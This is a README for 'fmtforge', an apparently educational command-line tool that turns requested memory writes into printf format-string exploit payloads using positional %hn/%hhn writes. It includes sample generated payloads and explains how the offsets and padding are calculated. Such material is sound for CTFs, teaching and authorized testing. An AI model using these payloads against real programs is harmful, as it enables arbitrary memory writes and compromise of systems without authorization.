# fmtforge

[![CI](https://github.com/noahv10fox-byte/fmtforge/actions/workflows/ci.yml/badge.svg)](https://github.com/noahv10fox-byte/fmtforge/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10+-blue.svg)](https://www.python.org/downloads/)

_Version: 0.1.0_

`fmtforge` turns a requested list of memory writes into a classic printf
format-string payload. It splits each value into small pieces, calculates the
address and stack-argument offsets, emits positioned `%n`-family writes, and
can check the result against a sparse simulated memory with `--check`.

It is an offline educational and analytical tool for labs, CTFs and
authorized security testing. It does not run a target process and it does not
discover stack offsets automatically.

## Installation

```sh
python -m pip install -e .
fmtforge --version
```

Development dependencies:

```sh
python -m pip install -e ".[dev]"
```

## Example

Write the 32-bit value `0x41424344` at address `0x404060`. On x86-64 the first
packed address is at stack argument index 6.

```text
$ fmtforge generate --offset 6 --write 0x404060=0x41424344 --check
payload = b'b@@\x00\x00\x00\x00\x00`@@\x00\x00\x00\x00\x00%16706c%6$hn%514c%7$hn'
length = 38 bytes
chunks = 2
format = %16706c%6$hn%514c%7$hn
check: OK
target 0: 0x0000000000404060 (4 bytes) = 0x41424344
printed_bytes = 17220
write_events = 2
```

The payload starts with two 8-byte little-endian addresses, sorted by their
16-bit piece value: `0x404062` receives `0x4142` and `0x404060` receives
`0x4344`. The format string first prints 16706 characters, writes `0x4142`
through `%6$hn`, prints 514 more characters (total 17220 = `0x4344`) and
writes through `%7$hn`. The memory image ends with the requested 32-bit value
at `0x404060`.

An eight-byte write uses four 16-bit pieces by default:

```text
$ fmtforge generate --offset 8 --write 0x602000=0x1122334455667788 --width 8 --check
payload = b'\x06 `\x00\x00\x00\x00\x00\x04 `\x00\x00\x00\x00\x00\x02 `\x00\x00\x00\x00\x00\x00 `\x00\x00\x00\x00\x00%4386c%8$hn%8738c%9$hn%8738c%10$hn%8738c%11$hn'
length = 78 bytes
chunks = 4
format = %4386c%8$hn%8738c%9$hn%8738c%10$hn%8738c%11$hn
check: OK
target 0: 0x0000000000602000 (8 bytes) = 0x1122334455667788
printed_bytes = 30600
write_events = 4
```

## Usage

```text
fmtforge generate --offset N --write ADDR=VALUE [options]
```

- `--offset N`: 1-based stack argument index of the first packed address.
- `--write ADDR=VALUE`: repeatable target write. Addresses and values accept
  decimal or `0x` hexadecimal.
- `--arch {32,64}`: pointer table width (default `64`).
- `--width {1,2,4,8}`: value width in bytes for all writes (default `4`).
- `--piece {1,2,4}`: bytes per conversion: `1` uses `%hhn`, `2` uses `%hn`,
  `4` uses `%n` (default `2`). The width must be a multiple of the piece size.
- `--output {repr,hex,raw}`: payload presentation (default `repr`). `hex`
  prints only the hex payload; `raw` writes the exact bytes to stdout. With
  `--check`, the report goes to stderr for `hex` and `raw` is rejected.
- `--check`: evaluate the generated payload in simulated memory and verify
  every requested write.

Example with a 32-bit argument table and single-byte writes:

```sh
fmtforge generate --offset 2 --arch 32 --piece 1 --width 4 --write 0x804a000=0xdeadbeef --check
```

## How the calculation works

1. Each write is split into little-endian pieces at addresses `address + i *
   piece`.
2. Pieces from all writes are sorted by numeric value, then by address.
   Printing only additively means the byte counter never needs to wrap.
3. For each piece, the payload emits `%<delta>c` when padding is needed and
   then `%<offset + position>$<modifier>`.
4. Addresses are packed in that same order into one pointer-sized slot per
   piece, so argument `offset + position` resolves to the right address.

## Limits

- The model assumes little-endian targets and contiguous pointer-sized stack
  slots. Big-endian targets are not supported.
- `--offset` is an input. `fmtforge` does not infer the real stack offset of a
  particular program, compiler or libc.
- Address tables often contain NUL bytes. The tool does not remove NUL bytes,
  newlines or other restricted bytes from the payload.
- `--piece 4` with large values can request a very large printed-byte count.
  The default 16-bit pieces keep the count at or below 65535 per chunk.
- The simulator implements only literal bytes, `%%`, `%c`/`%<width>c`, and
  positional `%n`, `%hn` and `%hhn`. It is a verification aid, not a full
  printf implementation.
- Use it only on binaries and systems you own or are explicitly authorized to
  test.

## Development

```sh
python -m ruff check .
python -m ruff format --check .
python -m mypy src
python -m pytest --cov --cov-fail-under=85
```

## License

MIT. See [LICENSE](LICENSE).
